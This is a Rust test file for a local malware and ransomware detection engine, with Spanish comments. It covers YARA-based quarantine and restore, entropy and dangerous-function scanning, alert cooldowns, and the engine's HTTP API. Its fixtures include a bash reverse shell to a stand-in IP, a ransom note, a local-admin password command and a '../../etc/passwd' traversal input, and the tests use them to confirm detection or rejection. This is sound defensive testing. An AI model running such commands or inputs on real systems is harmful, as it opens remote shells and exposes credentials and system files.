use privacy_guard_engine::api::Api;
use privacy_guard_engine::engine::{Ctx, Engine};
use privacy_guard_engine::paths::Paths;
use privacy_guard_engine::{ffi, ransomware};
use serde_json::Value;
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::Arc;

const NOTA: &[u8] = b"Your files have been encrypted. Send bitcoin to ...";

fn repo() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("..")
}

fn ctx(tmp: &Path) -> Ctx {
    std::env::remove_var("PRIVACY_GUARD_DB");
    let mut c = Ctx::new(Paths::with_dirs(tmp.join("data"), repo(), tmp.join("bin")));
    c.notificar = false;
    c
}

#[test]
fn nativo_c_y_cpp() {
    let t = tempfile::tempdir().unwrap();
    let elf = t.path().join("x.bin");
    fs::write(&elf, b"\x7fELF\x00strcpy\x00getsockopt\x00sscanf\x00gets\x00").unwrap();
    assert_eq!(ffi::detect_exec(&elf), Some(ffi::ExecKind::Elf));
    assert_eq!(ffi::scan_dangerous(&elf), vec!["gets", "strcpy"]);

    let txt = t.path().join("x.txt");
    fs::write(&txt, b"strcpy gets").unwrap();
    assert_eq!(ffi::detect_exec(&txt), None);
    assert!(ffi::scan_dangerous(&txt).is_empty());

    let uniforme = t.path().join("u");
    fs::write(&uniforme, (0..=255u8).cycle().take(1024).collect::<Vec<_>>()).unwrap();
    assert!((ffi::entropy_file(&uniforme, 0).unwrap() - 8.0).abs() < 1e-9);
    assert_eq!(ffi::entropy_file(&t.path().join("no_existe"), 0), None);
}

#[test]
fn restaurar_no_vuelve_a_cuarentena() {
    let t = tempfile::tempdir().unwrap();
    let c = ctx(t.path());
    let f = t.path().join("nota.txt");
    fs::write(&f, NOTA).unwrap();

    assert_eq!(c.analizar(&f).as_deref(), Some("yara:Detect_Ransomware_Note"));
    assert!(!f.exists());
    let items = c.quarantine.listar();
    assert_eq!(items.len(), 1);
    assert_eq!(items[0].original_path, f.display().to_string());

    let destino = c.quarantine.restaurar(&items[0].file, &c.whitelist).unwrap();
    assert_eq!(destino, f);
    assert_eq!(c.analizar(&f), None, "un archivo restaurado no se vuelve a bloquear");
    assert!(f.exists());
}

#[test]
fn regla_credenciales_y_autoexclusion() {
    let t = tempfile::tempdir().unwrap();
    let c = ctx(t.path());
    let f = t.path().join("robo.ps1");
    fs::write(&f, "net user admin password123").unwrap();
    assert_eq!(c.analizar(&f).as_deref(), Some("yara:Robo_Credenciales_Locales"));
    // Las propias reglas contienen las cadenas que buscan: nunca se analizan.
    assert_eq!(c.analizar(&repo().join("yara_rules/malware.yar")), None);
    assert!(repo().join("yara_rules/malware.yar").exists());
}

#[test]
fn ransomware_sin_falsos_positivos() {
    let t = tempfile::tempdir().unwrap();
    let mut d = ransomware::Detector::default();
    let f = t.path().join("recover_fotos.txt");
    fs::write(&f, "lista de fotos").unwrap();
    assert!(d.procesar(&f, 1000.0).is_none());

    let mut alertas = 0;
    for i in 0..30 {
        let f = t.path().join(format!("doc{i}.docx.locked"));
        fs::write(&f, b"x").unwrap();
        alertas += d.procesar(&f, 2000.0 + i as f64 * 0.1).is_some() as usize;
    }
    assert_eq!(alertas, 1, "con cooldown se avisa una sola vez");
}

/// Contrato de la API (docs/API.md) que consume la interfaz C#.
#[test]
fn contrato_api() {
    let t = tempfile::tempdir().unwrap();
    let watched = t.path().join("vigilada");
    fs::create_dir(&watched).unwrap();
    let api = Api { engine: Engine::new(Arc::new(ctx(t.path())), Some(vec![watched])), token: "secreto".into() };

    let (c, v) = api.manejar("GET", "/api/status", None, "");
    assert_eq!(c, 200);
    for k in ["active", "threats", "engine", "version"] {
        assert!(v.get(k).is_some(), "falta {k}");
    }

    assert_eq!(api.manejar("POST", "/api/toggle", None, r#"{"action":"start"}"#).0, 401);
    assert_eq!(api.manejar("POST", "/api/toggle", Some("secreto"), "basura").0, 400);
    let (c, v) = api.manejar("POST", "/api/toggle", Some("secreto"), r#"{"action":"start"}"#);
    assert_eq!((c, v["active"].as_bool()), (200, Some(true)));
    let (_, v) = api.manejar("POST", "/api/toggle", Some("secreto"), r#"{"action":"stop"}"#);
    assert_eq!(v["active"].as_bool(), Some(false));

    let (_, logs) = api.manejar("GET", "/api/logs?limit=5", None, "");
    let e = &logs.as_array().unwrap()[0];
    for k in ["fecha", "tipo", "titulo", "detalle", "color", "pid"] {
        assert!(e[k].is_string(), "evento sin {k}");
    }

    // Cuarentena por la API
    let f = t.path().join("malo.sh");
    fs::write(&f, "bash -i >& /dev/tcp/1.2.3.4/9 0>&1").unwrap();
    api.engine.ctx.analizar(&f);
    let (_, q) = api.manejar("GET", "/api/quarantine", None, "");
    let file = q[0]["file"].as_str().unwrap().to_string();
    for k in ["file", "original_path", "reason", "sha256"] {
        assert!(q[0][k].is_string());
    }
    let ataque = r#"{"file":"../../etc/passwd"}"#;
    assert_eq!(api.manejar("POST", "/api/quarantine/delete", Some("secreto"), ataque).0, 404);
    let body = serde_json::json!({"file": file}).to_string();
    let (c, v): (u16, Value) = api.manejar("POST", "/api/quarantine/restore", Some("secreto"), &body);
    assert_eq!(c, 200);
    assert_eq!(v["restored_to"].as_str(), Some(f.to_str().unwrap()));
    assert!(api.manejar("GET", "/api/rules", None, "").1.as_array().unwrap().len() >= 5);
}
